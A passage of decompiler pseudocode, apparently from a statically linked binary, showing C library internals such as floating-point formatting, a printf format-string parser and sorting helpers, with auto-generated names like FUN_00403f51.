      for (puVar13 = puVar24; puVar13 < puVar25; puVar13 = puVar13 + 1) {
        uVar15 = *puVar13;
        *puVar13 = uVar18 + (uVar15 >> (bVar12 & 0x1f));
        uVar18 = ((1 << (bVar12 & 0x1f)) - 1U & uVar15) * (1000000000 >> (bVar12 & 0x1f));
      }
      if (*puVar24 == 0) {
        puVar24 = puVar24 + 1;
      }
      if (uVar18 != 0) {
        *puVar25 = uVar18;
        puVar25 = puVar25 + 1;
      }
      puVar13 = puVar26;
      if (uVar21 != 0x66) {
        puVar13 = puVar24;
      }
      if ((long)uVar20 < (long)puVar25 - (long)puVar13 >> 2) {
        puVar25 = puVar13 + uVar20;
      }
      uVar8 = CONCAT71((int7)((ulong)(puVar13 + uVar20) >> 8),1);
    }
    if ((char)uVar8 != '\0') {
      local_1d10[0] = uVar17;
    }
    uVar20 = 0;
    if (puVar24 < puVar25) {
      uVar8 = (ulong)*puVar24;
      uVar17 = (int)((long)puVar26 - (long)puVar24 >> 2) * 9;
      for (uVar18 = 10; uVar20 = (ulong)uVar17, uVar18 <= *puVar24; uVar18 = uVar18 * 10) {
        uVar17 = uVar17 + 1;
      }
    }
    iVar4 = (iVar3 - (uint)(uVar21 != 0x66) * (int)uVar20) -
            ((uint)(iVar3 != 0) & (uint)CONCAT71((int7)(uVar8 >> 8),uVar21 == 0x67));
    if ((long)iVar4 < (((long)puVar25 - (long)puVar26 >> 2) + -1) * 9) {
      iVar4 = iVar4 + 0x24000;
      uVar17 = 10;
      iVar5 = iVar4 % 9;
      puVar13 = puVar26 + (long)(iVar4 / 9) + -0x3fff;
      while (iVar5 = iVar5 + 1, iVar5 != 9) {
        uVar17 = uVar17 * 10;
      }
      uVar18 = *puVar13;
      uVar15 = uVar18 % uVar17;
      if ((uVar15 != 0) || (puVar25 != puVar13 + 1)) {
        lVar31 = _DAT_00409d00;
        if ((((ulong)uVar18 / (ulong)uVar17 & 1) == 0) &&
           (((uVar17 != 1000000000 || (puVar13 <= puVar24)) || ((puVar13[-1] & 1) == 0)))) {
          lVar31 = (longdouble)_DAT_00409cdc;
        }
        if (uVar15 < (uint)((int)uVar17 >> 1)) {
          lVar29 = (longdouble)_DAT_00409ce0;
        }
        else if ((uVar15 != (int)uVar17 >> 1) || (lVar29 = (longdouble)1, puVar25 != puVar13 + 1)) {
          lVar29 = (longdouble)_DAT_00409ce4;
        }
        if ((uVar23 != 0) && (*local_1d38 == '-')) {
          lVar31 = -lVar31;
          lVar29 = -lVar29;
        }
        if (lVar31 == lVar29 + lVar31) {
          *puVar13 = uVar18 - uVar15;
        }
        else {
          *puVar13 = uVar17 + (uVar18 - uVar15);
          while (999999999 < *puVar13) {
            puVar14 = puVar13 + -1;
            *puVar13 = 0;
            if (puVar14 < puVar24) {
              puVar24[-1] = 0;
              puVar24 = puVar24 + -1;
            }
            *puVar14 = *puVar14 + 1;
            puVar13 = puVar14;
          }
          uVar17 = (int)((long)puVar26 - (long)puVar24 >> 2) * 9;
          for (uVar18 = 10; uVar20 = (ulong)uVar17, uVar18 <= *puVar24; uVar18 = uVar18 * 10) {
            uVar17 = uVar17 + 1;
          }
        }
      }
      if (puVar13 + 1 < puVar25) {
        puVar25 = puVar13 + 1;
      }
    }
    for (; (puVar24 < puVar25 && (puVar25[-1] == 0)); puVar25 = puVar25 + -1) {
    }
    uVar17 = (uint)uVar20;
    if (uVar21 == 0x67) {
      if (iVar3 == 0) {
        iVar3 = 1;
      }
      if (((int)uVar17 < iVar3) && (-5 < (int)uVar17)) {
        param_5 = param_5 - 1;
        uVar21 = iVar3 - (uVar17 + 1);
      }
      else {
        param_5 = param_5 - 2;
        uVar21 = iVar3 - 1;
      }
      uVar19 = (ulong)uVar21;
      if ((param_4 & 8) == 0) {
        iVar3 = 9;
        if ((puVar24 < puVar25) && (puVar25[-1] != 0)) {
          iVar3 = 0;
          for (uVar19 = 10; (int)((ulong)puVar25[-1] % uVar19) == 0;
              uVar19 = (ulong)(uint)((int)uVar19 * 10)) {
            iVar3 = iVar3 + 1;
          }
        }
        uVar8 = (ulong)(int)uVar21;
        if ((param_5 | 0x20) == 0x66) {
          uVar19 = (((long)puVar25 - (long)puVar26 >> 2) + -1) * 9 - (long)iVar3;
          if ((long)uVar19 < 0) {
            uVar19 = 0;
          }
          if ((long)uVar8 < (long)uVar19) {
            uVar19 = uVar8;
          }
        }
        else {
          uVar9 = ((((long)puVar25 - (long)puVar26 >> 2) + -1) * 9 + (long)(int)uVar17) -
                  (long)iVar3;
          if ((long)uVar9 < 0) {
            uVar9 = 0;
          }
          uVar19 = uVar8;
          if ((long)uVar9 <= (long)uVar8) {
            uVar19 = uVar9;
          }
        }
      }
    }
    iVar3 = (int)uVar19;
    uVar21 = 1;
    if (iVar3 == 0) {
      uVar21 = param_4 >> 3 & 1;
    }
    if (iVar3 <= (int)(0x7ffffffe - uVar21)) {
      iVar4 = uVar21 + 1 + iVar3;
      if ((param_5 | 0x20) == 0x66) {
        if (0x7fffffff - iVar4 < (int)uVar17) {
          return -1;
        }
        if (0 < (int)uVar17) {
          iVar4 = iVar4 + uVar17;
        }
      }
      else {
        puVar10 = (undefined1 *)
                  FUN_00403384((long)(int)(((int)uVar17 >> 0x1f ^ uVar17) - ((int)uVar17 >> 0x1f)),
                               local_1cfd);
        while ((long)(local_1cfd + -(long)puVar10) < 2) {
          puVar10 = puVar10 + -1;
          *puVar10 = 0x30;
        }
        local_1d48 = puVar10 + -2;
        puVar10[-2] = (char)param_5;
        puVar10[-1] = ((char)(uVar20 >> 0x18) >> 7 & 2U) + 0x2b;
        if ((long)(0x7fffffff - iVar4) < (long)(local_1cfd + -(long)local_1d48)) {
          return -1;
        }
        iVar4 = iVar4 + (int)(local_1cfd + -(long)local_1d48);
      }
      if (iVar4 <= (int)(0x7fffffff - uVar23)) {
        iVar4 = iVar4 + uVar23;
        FUN_0040330c(param_1,0x20,param_2,iVar4,param_4);
        FUN_004032f5(param_1,local_1d38,uVar23);
        FUN_0040330c(param_1,0x30,param_2,iVar4,param_4 ^ 0x10000);
        if ((param_5 | 0x20) == 0x66) {
          puVar13 = puVar24;
          if (puVar26 < puVar24) {
            puVar24 = puVar26;
            puVar13 = puVar26;
          }
          for (; puVar24 <= puVar26; puVar24 = puVar24 + 1) {
            pbVar11 = local_1cf4;
            pbVar7 = (byte *)FUN_00403384(*puVar24,pbVar11);
            if (puVar24 == puVar13) {
              if (pbVar7 == pbVar11) {
                pbVar7 = &local_1cf5;
                local_1cf5 = 0x30;
              }
            }
            else {
              while (local_1cfd < pbVar7) {
                pbVar7 = pbVar7 + -1;
                *pbVar7 = 0x30;
              }
            }
            FUN_004032f5(param_1,pbVar7,local_1cf4 + -(long)pbVar7);
          }
          if ((iVar3 != 0) || (iVar3 = 0, (param_4 & 8) != 0)) {
            FUN_004032f5(param_1,&DAT_00409ac3,1);
            while ((iVar3 = (int)uVar19, puVar24 < puVar25 && (0 < iVar3))) {
              pbVar11 = (byte *)FUN_00403384(*puVar24,local_1cf4);
              while (local_1cfd < pbVar11) {
                pbVar11 = pbVar11 + -1;
                *pbVar11 = 0x30;
              }
              iVar5 = 9;
              if (iVar3 < 10) {
                iVar5 = iVar3;
              }
              puVar24 = puVar24 + 1;
              FUN_004032f5(param_1,pbVar11,(long)iVar5);
              uVar19 = (ulong)(iVar3 - 9);
            }
          }
          FUN_0040330c(param_1,0x30,iVar3 + 9,9,0);
        }
        else {
          puVar26 = puVar24;
          if (puVar25 <= puVar24) {
            puVar25 = puVar24 + 1;
          }
          while ((iVar3 = (int)uVar19, puVar26 < puVar25 && (-1 < iVar3))) {
            pbVar11 = local_1cf4;
            pbVar7 = (byte *)FUN_00403384(*puVar26,pbVar11);
            if (pbVar7 == pbVar11) {
              pbVar7 = &local_1cf5;
              local_1cf5 = 0x30;
            }
            pbVar11 = pbVar7;
            if (puVar26 == puVar24) {
              pbVar11 = pbVar7 + 1;
              FUN_004032f5(param_1,pbVar7,1);
              if ((iVar3 != 0) || ((param_4 & 8) != 0)) {
                FUN_004032f5(param_1,&DAT_00409ac3,1);
              }
            }
            else {
              while (local_1cfd < pbVar11) {
                pbVar11 = pbVar11 + -1;
                *pbVar11 = 0x30;
              }
            }
            pbVar27 = local_1cf4 + -(long)pbVar11;
            pbVar7 = (byte *)(long)iVar3;
            if ((long)pbVar27 < (long)iVar3) {
              pbVar7 = pbVar27;
            }
            puVar26 = puVar26 + 1;
            FUN_004032f5(param_1,pbVar11,pbVar7);
            uVar19 = (ulong)(uint)(iVar3 - (int)pbVar27);
          }
          FUN_0040330c(param_1,0x30,iVar3 + 0x12,0x12,0);
          FUN_004032f5(param_1,local_1d48,local_1cfd + -(long)local_1d48);
        }
        FUN_0040330c(param_1,0x20,param_2,iVar4,param_4 ^ 0x2000);
        if (iVar4 <= param_2) {
          return param_2;
        }
        return iVar4;
      }
    }
  }
  return -1;
}


// ---------------------------------------------------------
// Function: FUN_00403f16 @ 00403f16
// ---------------------------------------------------------

void FUN_00403f16(undefined8 *param_1)

{
  uint uVar1;
  uint uVar2;
  
  uVar1 = 0;
  while( true ) {
    uVar2 = (int)*(char *)*param_1 - 0x30;
    if (9 < uVar2) break;
    if ((uVar1 < 0xccccccd) && ((int)uVar2 <= (int)(uVar1 * -10 + 0x7fffffff))) {
      uVar1 = uVar1 * 10 + uVar2;
    }
    else {
      uVar1 = 0xffffffff;
    }
    *param_1 = (char *)*param_1 + 1;
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00403f51 @ 00403f51
// ---------------------------------------------------------

int FUN_00403f51(long param_1,byte *param_2,uint *param_3,long param_4,long param_5)

{
  byte bVar1;
  bool bVar2;
  ulong uVar3;
  uint uVar4;
  undefined4 *puVar5;
  byte *pbVar6;
  uint uVar7;
  ulong uVar8;
  uint *puVar9;
  uint uVar10;
  int iVar11;
  long lVar12;
  byte *pbVar13;
  uint uVar14;
  undefined8 *puVar15;
  undefined *puVar16;
  byte bVar17;
  int iVar18;
  ulong uVar19;
  ulong uVar20;
  byte *pbVar21;
  bool bVar22;
  undefined1 local_8c [4];
  byte *local_88;
  undefined4 local_80;
  undefined4 local_7c;
  byte *local_78;
  undefined8 local_70;
  byte local_39 [9];
  
  iVar18 = 0;
  uVar20 = 0;
  bVar2 = false;
  local_88 = param_2;
switchD_00404346_caseD_5:
  do {
    pbVar21 = local_88;
    if (0x7fffffff - iVar18 < (int)uVar20) goto LAB_004047ef;
    iVar18 = iVar18 + (int)uVar20;
    if (*local_88 == 0) {
      if (param_1 != 0) {
        return iVar18;
      }
      if (!bVar2) {
        return 0;
      }
      lVar12 = 1;
      while( true ) {
        param_4 = param_4 + 0x10;
        iVar18 = *(int *)(param_5 + lVar12 * 4);
        if (iVar18 == 0) break;
        FUN_00403187(param_4,iVar18,param_3);
        lVar12 = lVar12 + 1;
        if (lVar12 == 10) {
          return 1;
        }
      }
      while (*(int *)(param_5 + lVar12 * 4) == 0) {
        lVar12 = lVar12 + 1;
        if (lVar12 == 10) {
          return 1;
        }
      }
LAB_004040e9:
      puVar5 = (undefined4 *)FUN_00400b9f();
      *puVar5 = 0x16;
      return -1;
    }
    for (; (pbVar13 = local_88, *local_88 != 0 && (*local_88 != 0x25)); local_88 = local_88 + 1) {
    }
    for (; (*local_88 == 0x25 && (local_88[1] == 0x25)); local_88 = local_88 + 2) {
      pbVar13 = pbVar13 + 1;
    }
    uVar19 = (long)pbVar13 - (long)pbVar21;
    if ((long)(0x7fffffff - iVar18) < (long)uVar19) goto LAB_004047ef;
    uVar20 = uVar19 & 0xffffffff;
    if (param_1 != 0) {
      FUN_004032f5(param_1,pbVar21,(long)(int)uVar19);
    }
  } while ((int)uVar19 != 0);
  uVar14 = (int)(char)local_88[1] - 0x30;
  if ((uVar14 < 10) && (local_88[2] == 0x24)) {
    local_88 = local_88 + 3;
    bVar2 = true;
  }
  else {
    local_88 = local_88 + 1;
    uVar14 = 0xffffffff;
  }
  uVar10 = 0;
  while( true ) {
    uVar7 = (int)(char)*local_88 - 0x20;
    if ((0x1f < uVar7) || ((0x12889U >> (uVar7 & 0x1f) & 1) == 0)) break;
    local_88 = local_88 + 1;
    uVar10 = uVar10 | 1 << ((byte)uVar7 & 0x1f);
  }
  if (*local_88 == 0x2a) {
    if (((int)(char)local_88[1] - 0x30U < 10) && (local_88[2] == 0x24)) {
      bVar2 = true;
      *(undefined4 *)(param_5 + -0xc0 + (long)(char)local_88[1] * 4) = 10;
      uVar7 = *(uint *)(param_4 + -0x300 + (long)(char)local_88[1] * 0x10);
      local_88 = local_88 + 3;
    }
    else {
      if (bVar2) goto LAB_004040e9;
      uVar7 = 0;
      if (param_1 != 0) {
        uVar7 = *param_3;
        if (uVar7 < 0x30) {
          puVar9 = (uint *)((ulong)uVar7 + *(long *)(param_3 + 4));
          *param_3 = uVar7 + 8;
        }
        else {
          puVar9 = *(uint **)(param_3 + 2);
          *(uint **)(param_3 + 2) = puVar9 + 2;
        }
        uVar7 = *puVar9;
      }
      local_88 = local_88 + 1;
    }
    if ((int)uVar7 < 0) {
      uVar10 = uVar10 | 0x2000;
      uVar7 = -uVar7;
    }
  }
  else {
    uVar7 = FUN_00403f16(&local_88);
    if ((int)uVar7 < 0) goto LAB_004047ef;
  }
  pbVar13 = (byte *)0xffffffffffffffff;
  uVar19 = uVar19 & 0xffffffff;
  if (*local_88 == 0x2e) {
    if (local_88[1] == 0x2a) {
      if (((int)(char)local_88[2] - 0x30U < 10) && (local_88[3] == 0x24)) {
        pbVar6 = local_88 + 4;
        *(undefined4 *)(param_5 + -0xc0 + (long)(char)local_88[2] * 4) = 10;
        uVar4 = *(uint *)(param_4 + -0x300 + (long)(char)local_88[2] * 0x10);
      }
      else {
        if (bVar2) goto LAB_004040e9;
        uVar4 = 0;
        if (param_1 != 0) {
          uVar4 = *param_3;
          if (uVar4 < 0x30) {
            puVar9 = (uint *)((ulong)uVar4 + *(long *)(param_3 + 4));
            *param_3 = uVar4 + 8;
          }
          else {
            puVar9 = *(uint **)(param_3 + 2);
            *(uint **)(param_3 + 2) = puVar9 + 2;
          }
          uVar4 = *puVar9;
        }
        pbVar6 = local_88 + 2;
      }
      pbVar13 = (byte *)(long)(int)uVar4;
      uVar19 = (ulong)(~uVar4 >> 0x1f);
      local_88 = pbVar6;
    }
    else {
      local_88 = local_88 + 1;
      iVar11 = FUN_00403f16(&local_88);
      uVar19 = 1;
      pbVar13 = (byte *)(long)iVar11;
    }
  }
  uVar3 = 0;
  do {
    uVar8 = uVar3;
    if (0x39 < (int)(char)*local_88 - 0x41U) goto LAB_004040e9;
    pbVar6 = local_88 + 1;
    bVar1 = (&DAT_00409860)[uVar8 * 0x3a + (long)((char)*local_88 + -0x41)];
    uVar3 = (ulong)bVar1;
    local_88 = pbVar6;
  } while (bVar1 - 1 < 8);
  uVar4 = (uint)bVar1;
  if (uVar4 == 0) goto LAB_004040e9;
  if (uVar4 == 0x15) {
    if (-1 < (int)uVar14) goto LAB_004040e9;
LAB_004042e8:
    if (param_1 == 0) goto switchD_00404346_caseD_5;
  }
  else {
    if (-1 < (int)uVar14) {
      *(uint *)(param_5 + (long)(int)uVar14 * 4) = uVar4;
      puVar15 = (undefined8 *)((long)(int)uVar14 * 0x10 + param_4);
      local_78 = (byte *)*puVar15;
      local_70 = puVar15[1];
      goto LAB_004042e8;
    }
    if (param_1 == 0) {
      return 0;
    }
    FUN_00403187(&local_78,(ulong)bVar1,param_3);
    pbVar13 = (byte *)(long)(int)pbVar13;
  }
  bVar17 = (byte)uVar19;
  bVar1 = local_88[-1];
  iVar11 = (int)(char)bVar1;
  if (((int)uVar8 != 0) && ((bVar1 & 0xf) == 3)) {
    iVar11 = (int)(char)(bVar1 & 0xdf);
  }
  if ((uVar10 & 0x2000) != 0) {
    uVar10 = uVar10 & 0xfffeffff;
  }
  uVar14 = 0;
  uVar4 = (uint)pbVar13;
  switch(iVar11) {
  case 0x41:
  case 0x45:
  case 0x46:
  case 0x47:
  case 0x61:
  case 0x65:
  case 0x66:
  case 0x67:
    if ((-1 < (int)uVar4) || ((uVar19 & 1) == 0)) goto LAB_00404659;
    goto LAB_004047ef;
  default:
    puVar16 = &DAT_00409ac5;
    goto LAB_0040468a;
  case 0x43:
    local_7c = 0;
    pbVar13 = (byte *)0xffffffff;
    local_80 = SUB84(local_78,0);
    local_78 = (byte *)&local_80;
  case 0x53:
    uVar20 = 0;
    pbVar21 = local_78;
    while ((uVar20 < (ulong)(long)(int)pbVar13 && (*(int *)pbVar21 != 0))) {
      pbVar21 = pbVar21 + 4;
      iVar11 = FUN_00407edb(local_8c);
      if (iVar11 < 0) {
        return -1;
      }
      if ((long)(int)pbVar13 - uVar20 < (ulong)(long)iVar11) break;
      uVar20 = uVar20 + (long)iVar11;
    }
    if (0x7fffffff < uVar20) goto LAB_004047ef;
    uVar14 = (uint)uVar20;
    uVar19 = 0;
    FUN_0040330c(param_1,0x20,uVar7,uVar20 & 0xffffffff,uVar10);
    pbVar21 = local_78;
    while ((uVar19 < uVar20 && (*(int *)pbVar21 != 0))) {
      pbVar21 = pbVar21 + 4;
      iVar11 = FUN_00407edb(local_8c);
      uVar19 = uVar19 + (long)iVar11;
      if (uVar20 < uVar19) break;
      FUN_004032f5(param_1,local_8c);
    }
    FUN_0040330c(param_1,0x20,uVar7,uVar14,uVar10 ^ 0x2000);
    if ((int)uVar14 <= (int)uVar7) {
      uVar14 = uVar7;
    }
    uVar20 = (ulong)uVar14;
    break;
  case 0x58:
  case 0x78:
    goto switchD_00404333_caseD_58;
  case 99:
    uVar10 = uVar10 & 0xfffeffff;
    puVar16 = &DAT_00409ac5;
    iVar11 = 1;
    pbVar6 = local_39 + 1;
    pbVar21 = local_39;
    local_39[0] = (byte)local_78;
    goto LAB_004046a2;
  case 100:
  case 0x69:
    if ((long)local_78 < 0) {
      local_78 = (byte *)-(long)local_78;
      uVar14 = 1;
      goto LAB_0040449d;
    }
    if ((uVar10 >> 0xb & 1) == 0) {
      puVar16 = &DAT_00409ac7;
      bVar22 = (uVar10 & 1) == 0;
      if (bVar22) {
        puVar16 = &DAT_00409ac5;
      }
      uVar14 = (uint)!bVar22;
    }
    else {
      uVar14 = 1;
      puVar16 = &DAT_00409ac6;
    }
    goto LAB_004044b0;
  case 0x6d:
    puVar5 = (undefined4 *)FUN_00400b9f();
    pbVar21 = (byte *)FUN_00405e36(*puVar5);
    pbVar13 = (byte *)(long)(int)uVar4;
    goto LAB_00404598;
  case 0x6e:
    switch(uVar8) {
    case 0:
      *(int *)local_78 = iVar18;
      break;
    case 1:
    case 2:
    case 6:
    case 7:
      *(long *)local_78 = (long)iVar18;
      break;
    case 3:
      *(short *)local_78 = (short)iVar18;
      break;
    case 4:
      *local_78 = (byte)iVar18;
    }
    break;
  case 0x6f:
    pbVar21 = local_39 + 1;
    for (pbVar6 = local_78; pbVar6 != (byte *)0x0; pbVar6 = (byte *)((ulong)pbVar6 >> 3)) {
      pbVar21 = pbVar21 + -1;
      *pbVar21 = ((byte)pbVar6 & 7) + 0x30;
    }
    if ((uVar10 & 8) == 0) goto LAB_004044db;
    puVar16 = &DAT_00409ac5;
    if ((long)(int)uVar4 <= (long)(local_39 + (1 - (long)pbVar21))) {
      puVar16 = &DAT_00409aca;
    }
    uVar14 = (uint)((long)(int)uVar4 <= (long)(local_39 + (1 - (long)pbVar21)));
    goto LAB_004044e4;
  case 0x70:
    iVar11 = 0x78;
    if (uVar4 < 0x10) {
      pbVar13 = (byte *)0x10;
    }
    uVar10 = uVar10 | 8;
    goto switchD_00404333_caseD_58;
  case 0x73:
    pbVar21 = &DAT_00409acf;
    if (local_78 != (byte *)0x0) {
      pbVar21 = local_78;
    }
LAB_00404598:
    pbVar6 = (byte *)0x7fffffff;
    if (-1 < (int)pbVar13) {
      pbVar6 = pbVar13;
    }
    lVar12 = FUN_00405430(pbVar21,pbVar6);
    pbVar6 = pbVar21 + lVar12;
    if ((-1 < (int)pbVar13) || (*pbVar6 == 0)) {
      iVar11 = (int)lVar12;
      uVar10 = uVar10 & 0xfffeffff;
      puVar16 = &DAT_00409ac5;
      goto LAB_004046a2;
    }
    goto LAB_004047ef;
  case 0x75:
LAB_0040449d:
    puVar16 = &DAT_00409ac5;
LAB_004044b0:
    pbVar21 = (byte *)FUN_00403384(local_78,local_39 + 1);
    pbVar13 = (byte *)(long)(int)uVar4;
    goto LAB_004044e4;
  }
  goto switchD_00404346_caseD_5;
switchD_00404333_caseD_58:
  pbVar21 = local_39 + 1;
  for (pbVar6 = local_78; pbVar6 != (byte *)0x0; pbVar6 = (byte *)((ulong)pbVar6 >> 4)) {
    pbVar21 = pbVar21 + -1;
    *pbVar21 = (byte)iVar11 & 0x20 | "0123456789ABCDEF-0X+0X 0X-0x+0x 0x"[(uint)pbVar6 & 0xf];
  }
  if ((local_78 == (byte *)0x0) || ((uVar10 & 8) == 0)) {
LAB_004044db:
    puVar16 = &DAT_00409ac5;
  }
  else {
    uVar14 = 2;
    puVar16 = &DAT_00409ac5 + (iVar11 >> 4);
  }
LAB_004044e4:
  iVar11 = (int)pbVar13;
  if ((iVar11 < 0) && ((bVar17 & 1) != 0)) goto LAB_004047ef;
  if (-1 < iVar11) {
    uVar10 = uVar10 & 0xfffeffff;
  }
  if ((iVar11 == 0) && (local_78 == (byte *)0x0)) {
    pbVar6 = local_39 + 1;
    iVar11 = 0;
    pbVar21 = pbVar6;
  }
  else {
    if ((long)pbVar13 <= (long)(local_39 + ((ulong)(local_78 == (byte *)0x0) - (long)pbVar21) + 1))
    {
      pbVar13 = local_39 + ((ulong)(local_78 == (byte *)0x0) - (long)pbVar21) + 1;
    }
LAB_0040468a:
    iVar11 = (int)pbVar13;
    pbVar6 = local_39 + 1;
  }
LAB_004046a2:
  uVar19 = (long)pbVar6 - (long)pbVar21;
  if ((long)iVar11 < (long)uVar19) {
    iVar11 = (int)uVar19;
  }
  if ((int)(0x7fffffff - uVar14) < iVar11) goto LAB_004047ef;
  uVar4 = iVar11 + uVar14;
  if ((int)uVar7 < (int)uVar4) {
    uVar7 = uVar4;
  }
  if (0x7fffffff - iVar18 < (int)uVar7) goto LAB_004047ef;
  FUN_0040330c(param_1,0x20,uVar7,uVar4,uVar10);
  uVar20 = (ulong)uVar7;
  FUN_004032f5(param_1,puVar16,uVar14);
  FUN_0040330c(param_1,0x30,uVar7,uVar4,uVar10 ^ 0x10000);
  FUN_0040330c(param_1,0x30,iVar11,uVar19 & 0xffffffff,0);
  FUN_004032f5(param_1,pbVar21,uVar19);
  FUN_0040330c(param_1,0x20,uVar7,uVar4,uVar10 ^ 0x2000);
  goto switchD_00404346_caseD_5;
LAB_00404659:
  uVar14 = FUN_004033a4(param_1,uVar7,(ulong)pbVar13 & 0xffffffff,uVar10,iVar11,pbVar13,local_78);
  uVar20 = (ulong)uVar14;
  if ((int)uVar14 < 0) {
LAB_004047ef:
    puVar5 = (undefined4 *)FUN_00400b9f();
    *puVar5 = 0x4b;
    return -1;
  }
  goto switchD_00404346_caseD_5;
}


// ---------------------------------------------------------
// Function: FUN_004048aa @ 004048aa
// ---------------------------------------------------------

undefined4 FUN_004048aa(uint *param_1,undefined8 param_2,undefined4 *param_3)

{
  uint uVar1;
  long lVar2;
  int iVar3;
  undefined4 uVar4;
  long lVar5;
  undefined4 *puVar6;
  undefined4 auStack_168 [6];
  undefined4 local_150 [10];
  undefined1 local_128 [80];
  undefined1 local_d8 [168];
  
  uVar4 = 0xffffffff;
  puVar6 = local_150;
  for (lVar5 = 10; lVar5 != 0; lVar5 = lVar5 + -1) {
    *puVar6 = 0;
    puVar6 = puVar6 + 1;
  }
  puVar6 = auStack_168;
  for (lVar5 = 6; lVar5 != 0; lVar5 = lVar5 + -1) {
    *puVar6 = *param_3;
    param_3 = param_3 + 1;
    puVar6 = puVar6 + 1;
  }
  iVar3 = FUN_00403f51(0,param_2,auStack_168,local_d8,local_150);
  if (-1 < iVar3) {
    iVar3 = 0;
    if (-1 < (int)param_1[0x23]) {
      iVar3 = FUN_00408338(param_1);
    }
    uVar1 = *param_1;
    if (*(char *)((long)param_1 + 0x8a) < '\x01') {
      *param_1 = uVar1 & 0xffffffdf;
    }
    lVar5 = 0;
    if (*(long *)(param_1 + 0x18) == 0) {
      lVar5 = *(long *)(param_1 + 0x16);
      param_1[0x18] = 0x50;
      param_1[0x19] = 0;
      *(undefined1 **)(param_1 + 0x16) = local_128;
      *(undefined1 **)(param_1 + 0xe) = local_128;
      *(undefined1 **)(param_1 + 10) = local_128;
      *(undefined1 **)(param_1 + 8) = local_d8;
    }
    uVar4 = FUN_00403f51(param_1,param_2,auStack_168,local_d8,local_150);
    if (lVar5 != 0) {
      (**(code **)(param_1 + 0x12))(param_1,0,0);
      lVar2 = *(long *)(param_1 + 10);
      *(long *)(param_1 + 0x16) = lVar5;
      param_1[0x18] = 0;
      param_1[0x19] = 0;
      param_1[8] = 0;
      param_1[9] = 0;
      param_1[0xe] = 0;
      param_1[0xf] = 0;
      param_1[10] = 0;
      param_1[0xb] = 0;
      if (lVar2 == 0) {
        uVar4 = 0xffffffff;
      }
    }
    if ((*param_1 & 0x20) != 0) {
      uVar4 = 0xffffffff;
    }
    *param_1 = uVar1 & 0x20 | *param_1;
    if (iVar3 != 0) {
      FUN_0040838c(param_1);
    }
  }
  return uVar4;
}


// ---------------------------------------------------------
// Function: FUN_004049f3 @ 004049f3
// ---------------------------------------------------------

void FUN_004049f3(ulong param_1,long *param_2,int param_3)

{
  long *plVar1;
  ulong uVar2;
  undefined1 local_138 [264];
  
  if (1 < param_3) {
    param_2[param_3] = (long)local_138;
    for (; param_1 != 0; param_1 = param_1 - uVar2) {
      uVar2 = 0x100;
      if (param_1 < 0x101) {
        uVar2 = param_1;
      }
      FUN_00405953(param_2[param_3],*param_2,uVar2);
      plVar1 = param_2;
      do {
        FUN_00405953(*plVar1,plVar1[1],uVar2);
        *plVar1 = *plVar1 + uVar2;
        plVar1 = plVar1 + 1;
      } while (plVar1 != param_2 + (ulong)(param_3 - 1) + 1);
    }
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00404a8f @ 00404a8f
// ---------------------------------------------------------

void FUN_00404a8f(ulong *param_1,uint param_2)

{
  ulong uVar1;
  byte bVar2;
  
  if (0x3f < param_2) {
    uVar1 = *param_1;
    param_2 = param_2 - 0x40;
    *param_1 = 0;
    param_1[1] = uVar1;
  }
  bVar2 = (byte)param_2;
  param_1[1] = param_1[1] << (bVar2 & 0x3f) | *param_1 >> (0x40 - bVar2 & 0x3f);
  *param_1 = *param_1 << (bVar2 & 0x3f);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00404ad0 @ 00404ad0
// ---------------------------------------------------------

void FUN_00404ad0(ulong *param_1,uint param_2)

{
  ulong uVar1;
  byte bVar2;
  
  if (0x3f < param_2) {
    uVar1 = param_1[1];
    param_2 = param_2 - 0x40;
    param_1[1] = 0;
    *param_1 = uVar1;
  }
  bVar2 = (byte)param_2;
  *param_1 = *param_1 >> (bVar2 & 0x3f) | param_1[1] << (0x40 - bVar2 & 0x3f);
  param_1[1] = param_1[1] >> (bVar2 & 0x3f);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00404b12 @ 00404b12
// ---------------------------------------------------------

void FUN_00404b12(long param_1,long param_2,code *param_3,int param_4,long param_5)

{
  int iVar1;
  long lVar2;
  long lVar3;
  long local_3c0;
  long alStack_3b8 [113];
  
  lVar2 = 0;
  local_3c0 = param_1;
  while( true ) {
    if (param_4 < 2) break;
    lVar3 = param_1 + -param_2;
    param_1 = param_1 + (-param_2 - *(long *)(param_5 + -0x10 + (long)param_4 * 8));
    iVar1 = (*param_3)(local_3c0,param_1);
    if (-1 < iVar1) {
      iVar1 = (*param_3)(local_3c0,lVar3);
      if (-1 < iVar1) break;
    }
    iVar1 = (*param_3)(param_1,lVar3);
    if (iVar1 < 0) {
      alStack_3b8[lVar2] = lVar3;
      param_4 = param_4 + -2;
    }
    else {
      alStack_3b8[lVar2] = param_1;
      param_4 = param_4 + -1;
      lVar3 = param_1;
    }
    lVar2 = lVar2 + 1;
    param_1 = lVar3;
  }
  FUN_004049f3(param_2,&local_3c0,(int)lVar2 + 1);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00404bd1 @ 00404bd1
// ---------------------------------------------------------

void FUN_00404bd1(long param_1,long param_2,code *param_3,long *param_4,int param_5,int param_6,
                 long param_7)

{
  ulong uVar1;
  long lVar2;
  int iVar3;
  uint uVar4;
  ulong uVar5;
  long lVar6;
  long lVar7;
  long local_3d0;
  ulong local_3c8;
  long local_3c0 [114];
  
  lVar7 = 1;
  local_3d0 = *param_4;
  local_3c8 = param_4[1];
  local_3c0[0] = param_1;
  while ((local_3d0 != 1 || (local_3c8 != 0))) {
    lVar6 = param_1 - *(long *)(param_7 + (long)param_5 * 8);
    iVar3 = (*param_3)(lVar6,local_3c0[0]);
    if (iVar3 < 1) break;
    if ((param_6 == 0) && (1 < param_5)) {
      lVar2 = *(long *)(param_7 + -0x10 + (long)param_5 * 8);
      iVar3 = (*param_3)(-param_2 + param_1,lVar6);
      if ((-1 < iVar3) || (iVar3 = (*param_3)((-param_2 - lVar2) + param_1,lVar6), -1 < iVar3))
      goto LAB_00404cc2;
    }
    local_3c0[lVar7] = lVar6;
    uVar1 = 0;
    if (local_3d0 - 1U != 0) {
      for (; (local_3d0 - 1U >> uVar1 & 1) == 0; uVar1 = uVar1 + 1) {
      }
    }
    uVar5 = uVar1 & 0xffffffff;
    if ((int)uVar1 == 0) {
      lVar2 = 0;
      if (local_3c8 != 0) {
        for (; (local_3c8 >> lVar2 & 1) == 0; lVar2 = lVar2 + 1) {
        }
      }
      uVar4 = (int)lVar2 + 0x40;
